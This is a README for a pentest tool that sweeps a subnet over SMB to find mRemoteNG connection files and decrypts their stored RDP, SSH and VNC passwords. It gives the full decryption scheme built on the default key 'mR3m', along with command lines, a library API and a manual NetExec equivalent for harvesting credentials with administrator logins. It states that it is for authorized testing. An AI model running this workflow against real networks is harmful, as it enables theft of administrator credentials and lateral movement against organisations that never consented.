# mremoteng-hunter

Discover and decrypt [mRemoteNG](https://mremoteng.org/) stored credentials in
a single tool. It sweeps a network for `confCons.xml` files with
[NetExec](https://github.com/Pennyw0rth/NetExec), then decrypts every stored
password **natively** — no external decryption script required.

> [!WARNING]
> **Authorized use only.** This tool is for penetration testing under a signed
> engagement, CTF competitions, and personal lab use. Running it against systems
> you do not own or lack **written** permission to test is illegal. You are
> solely responsible for how you use it.

---

## Table of contents

- [What it does](#what-it-does)
- [How it works](#how-it-works)
  - [The mRemoteNG weakness](#the-mremoteng-weakness)
  - [Encryption scheme](#encryption-scheme)
  - [Storage layouts](#storage-layouts)
  - [Pipeline](#pipeline)
- [Install](#install)
- [Usage](#usage)
  - [`decrypt`](#decrypt--offline-decryption)
  - [`discover`](#discover--find-config-files)
  - [`run`](#run--full-chain)
  - [Output formats](#output-formats)
- [Library API](#library-api)
- [Manual equivalent](#manual-equivalent)
- [Development](#development)
- [Troubleshooting](#troubleshooting)
- [Project layout](#project-layout)
- [References](#references)

---

## What it does

mRemoteNG is a Windows remote-connection manager. Admins store RDP / SSH / VNC
credentials in it, saved to `confCons.xml`. Those passwords are encrypted — but
with a **hardcoded default key** when no custom master password is set. Anyone
who can read the file can recover the plaintext.

`mremoteng-hunter` automates the full post-exploitation loot workflow:

1. **Discover** — find `confCons.xml` (and `.backup` / `.settings`) across a
   subnet over SMB, or on the local filesystem.
2. **Decrypt** — parse the XML and recover every credential natively.
3. **Report** — output as a table, JSON, or CSV.

---

## How it works

### The mRemoteNG weakness

When a user does **not** set a custom master password, mRemoteNG encrypts every
stored password with the constant string `mR3m` as the key material. This is
public and documented (CVE-2020-24307 and related). Result: read access to the
config file = plaintext credentials.

If the user *did* set a custom master password, pass it with `-p/--password`.

### Encryption scheme

Each password field is a base64 blob decrypted as follows:

| Component        | Value                                                        |
|------------------|-------------------------------------------------------------|
| KDF              | PBKDF2-HMAC-**SHA1**, 32-byte output key                     |
| Iterations       | read from the file's `KdfIterations` attribute (default 1000)|
| Cipher           | AES-**GCM** (default `BlockCipherMode`)                      |
| Default password | `mR3m`                                                       |
| Associated data  | the 16-byte salt                                             |

Blob byte layout (after base64 decode):

```
┌────────────┬─────────────┬───────────────────────┬────────────┐
│ salt (16)  │ nonce (16)  │ ciphertext (variable) │ tag (16)   │
└────────────┴─────────────┴───────────────────────┴────────────┘
   [0:16]        [16:32]           [32:-16]            [-16:]
```

Decryption steps:

```
blob  = base64_decode(field)
salt  = blob[0:16]
nonce = blob[16:32]
tag   = blob[-16:]
ct    = blob[32:-16]
key   = PBKDF2_HMAC_SHA1(password, salt, iterations, dklen=32)
plain = AES_GCM(key, nonce).decrypt_and_verify(ct, tag, aad=salt)
```

Implemented in [`mremoteng_hunter/decrypt.py`](mremoteng_hunter/decrypt.py). GCM
is the mRemoteNG default and is fully supported; CBC/CFB are uncommon and raise
a clear error.

### Storage layouts

The parser ([`parser.py`](mremoteng_hunter/parser.py)) handles both:

- **Per-node encryption** *(default)* — each `<Node>` carries its own encrypted
  `Password` attribute.
- **Full-file encryption** (`FullFileEncryption="true"`) — the whole node tree
  is one encrypted blob stored as the root element text; it is decrypted first,
  then parsed.

Nested `Container` nodes (folders) are walked recursively, and each connection
records its container path (e.g. `Servers/Prod`).

### Pipeline

```mermaid
flowchart LR
    A[targets / local path] --> B{mode}
    B -->|remote| C[NetExec SMB spider]
    B -->|local| D[filesystem scan]
    C --> E[loot/*/confCons.xml]
    D --> E
    E --> F[parse XML tree]
    F --> G[decrypt each field<br/>AES-GCM + PBKDF2]
    G --> H[table / json / csv]
```

---

## Install

```bash
git clone <this-repo> && cd mremoteng-hunter
python -m venv .venv && source .venv/bin/activate
pip install -e .
```

Requires **Python 3.11+**. Remote discovery additionally needs
[NetExec](https://github.com/Pennyw0rth/NetExec) (`nxc`) on `PATH`. Offline
decryption has no external tool dependency.

Runtime dependencies: `pycryptodome`, `lxml`, `click`, `rich`.

---

## Usage

The tool exposes three subcommands:

| Command    | Purpose                                                    |
|------------|-----------------------------------------------------------|
| `decrypt`  | Decrypt config files you already have (fully offline)     |
| `discover` | Find config files (NetExec subnet sweep or local scan)    |
| `run`      | Full chain: discover across a subnet, then decrypt        |

Global flags: `-h/--help`, `--version`.

### `decrypt` — offline decryption

Decrypt one or more `confCons.xml` files.

```bash
mremoteng-hunter decrypt FILE [FILE ...] [OPTIONS]
```

| Option              | Default        | Description                                   |
|---------------------|----------------|-----------------------------------------------|
| `FILE...`           | *(required)*   | One or more config files to decrypt           |
| `-p, --password`    | `mR3m`         | Custom master password (if the user set one)  |
| `-i, --iterations`  | *(from file)*  | Override KDF iterations                        |
| `-f, --format`      | `table`        | Output format: `table`, `json`, `csv`         |

Examples:

```bash
# single file, default password, table output
mremoteng-hunter decrypt confCons.xml

# custom master password, JSON output
mremoteng-hunter decrypt confCons.xml -p 'CorpMaster2026' -f json

# batch every file harvested into loot/, as CSV
mremoteng-hunter decrypt loot/**/confCons.xml -f csv
```

A field that fails to decrypt (wrong password, corruption) does **not** abort
the run — it is reported per-connection in the `error` column while the rest
continue.

### `discover` — find config files

Locate `confCons.xml` / `confCons.backup` / `mRemoteNG.settings`. Two modes,
selected automatically: **local** if `--local` is given (or `--targets` is
omitted), otherwise **remote** via NetExec.

```bash
mremoteng-hunter discover [OPTIONS]
```

| Option             | Default   | Description                                          |
|--------------------|-----------|------------------------------------------------------|
| `--targets`        | —         | NetExec target spec: CIDR, range, host, or file      |
| `-u, --username`   | —         | SMB username *(remote mode)*                          |
| `-p, --password`   | —         | SMB password *(remote mode)*                          |
| `-d, --domain`     | —         | SMB domain                                            |
| `-o, --output`     | `loot`    | Directory to download harvested files into           |
| `--local`          | —         | Local mode: root path to scan (repeatable)           |
| `--nxc-bin`        | *(auto)*  | Path/name of the NetExec binary                      |
| `--nxc-arg`        | —         | Extra raw argument passed through to `nxc` (repeatable)|

Examples:

```bash
# local scan (post-exploit on a single box) — repeat --local for multiple roots
mremoteng-hunter discover --local /home --local 'C:\Users'

# subnet sweep, download hits into loot/
mremoteng-hunter discover --targets 10.10.5.0/24 -u administrator -p 'Password7' -o loot/

# pass a targets file and extra nxc flags
mremoteng-hunter discover --targets hosts.txt -u svc -p 'pass' --nxc-arg --local-auth
```

The exact `nxc` command that was executed is printed to stderr so you can
reproduce or tweak it by hand.

### `run` — full chain

Discover across a subnet, then decrypt everything found, in one call.

```bash
mremoteng-hunter run --targets SPEC -u USER -p PASS [OPTIONS]
```

| Option                | Default   | Description                                       |
|-----------------------|-----------|---------------------------------------------------|
| `--targets`           | *(required)* | NetExec target spec                            |
| `-u, --username`      | *(required)* | SMB username                                    |
| `-p, --password`      | *(required)* | SMB password                                    |
| `-d, --domain`        | —         | SMB domain                                         |
| `-o, --output`        | `loot`    | Loot download directory                            |
| `--master-password`   | `mR3m`    | mRemoteNG master password for decryption          |
| `--nxc-bin`           | *(auto)*  | Path/name of the NetExec binary                   |
| `-f, --format`        | `table`   | Output format: `table`, `json`, `csv`             |

Example:

```bash
mremoteng-hunter run --targets 10.10.5.0/24 -u administrator -p 'Password7' -f table
```

> **Note:** SMB credentials (`-p`) and the mRemoteNG master password
> (`--master-password`) are two different things. The first authenticates to the
> remote host; the second decrypts the recovered file.

### Output formats

- **`table`** — human-readable, colorized (via `rich`). Failed decryptions show
  in red.
- **`json`** — array of connection objects; ideal for piping into `jq` or other
  tooling.
- **`csv`** — spreadsheet-friendly, written to stdout.

Each connection record carries: `name`, `hostname`, `protocol`, `port`,
`domain`, `username`, `password`, `path` (container), `error`, `source` (file).

Example JSON:

```json
[
  {
    "name": "DC01",
    "hostname": "10.10.5.10",
    "protocol": "RDP",
    "port": "3389",
    "domain": "CORP",
    "username": "administrator",
    "password": "Summer2026!",
    "path": "",
    "error": "",
    "source": "loot/10.10.5.10/confCons.xml"
  }
]
```

---

## Library API

The core is importable if you want to script it directly:

```python
from mremoteng_hunter.parser import parse_file
from mremoteng_hunter.decrypt import decrypt_gcm, encrypt_gcm

# decrypt a whole file
parsed = parse_file("confCons.xml", password="mR3m")
for conn in parsed.connections:
    print(conn.username, conn.password, "@", conn.hostname)

# decrypt a single field
plain = decrypt_gcm("<base64 blob>", password="mR3m", iterations=1000)

# encrypt (build lab fixtures / test vectors)
blob = encrypt_gcm("S3cr3t!", password="mR3m")
```

`encrypt_gcm` produces mRemoteNG-compatible blobs — useful for generating test
data without a real mRemoteNG install.

---

## Manual equivalent

This tool automates the classic pentest workflow:

```bash
# 1. find config files across the subnet
nxc smb 10.10.5.0/24 -u administrator -p 'Password7' \
  -X 'Get-ChildItem -Path C: -Recurse -Filter *confCons.xml'

# 2. decrypt (reimplemented natively here)
#    https://github.com/haseebT/mRemoteNG-Decrypt
#    https://github.com/gquere/mRemoteNG_password_decrypt
```

---

## Development

```bash
pip install -e ".[dev]"
pytest -q          # round-trip + parsing tests
ruff check .       # lint
```

Tests use `encrypt_gcm` to build fixtures and verify the full
encrypt → parse → decrypt round trip, including nested containers, custom
iterations, and wrong-password handling. CI runs lint + tests on Python 3.11
and 3.12 (see [`.github/workflows/ci.yml`](.github/workflows/ci.yml)).

---

## Troubleshooting

| Symptom                                   | Cause / fix                                                                 |
|-------------------------------------------|-----------------------------------------------------------------------------|
| `authentication failed (wrong password?)` | Wrong master password — pass the real one with `-p`.                         |
| `block cipher mode 'CBC' not supported`   | File uses a non-GCM mode (rare). Open an issue with a sample.                |
| `NetExec not found on PATH`               | Install `netexec`, or point to it with `--nxc-bin`.                          |
| `discover` finds nothing locally          | Local scan matches exact names (`confCons.xml`); check the paths in `--local`.|
| Table wraps / looks cramped               | Terminal too narrow — use `-f json` or `-f csv`, or widen the window.        |

---

## Project layout

```
mremoteng-hunter/
├── mremoteng_hunter/
│   ├── cli.py         # click CLI: decrypt / discover / run
│   ├── decrypt.py     # native AES-GCM decrypt + encrypt helper
│   ├── parser.py      # confCons.xml → Connection records
│   └── discover.py    # NetExec wrapper + local filesystem scan
├── tests/
│   ├── test_decrypt.py
│   └── fixtures/confCons_sample.xml
├── .github/workflows/ci.yml
├── pyproject.toml
├── requirements.txt
└── readme.md
```

---

## References

- [haseebT/mRemoteNG-Decrypt](https://github.com/haseebT/mRemoteNG-Decrypt)
- [gquere/mRemoteNG_password_decrypt](https://github.com/gquere/mRemoteNG_password_decrypt)
- [Pennyw0rth/NetExec](https://github.com/Pennyw0rth/NetExec)
- [mRemoteNG](https://mremoteng.org/)

---

## License

MIT — see [LICENSE](LICENSE).
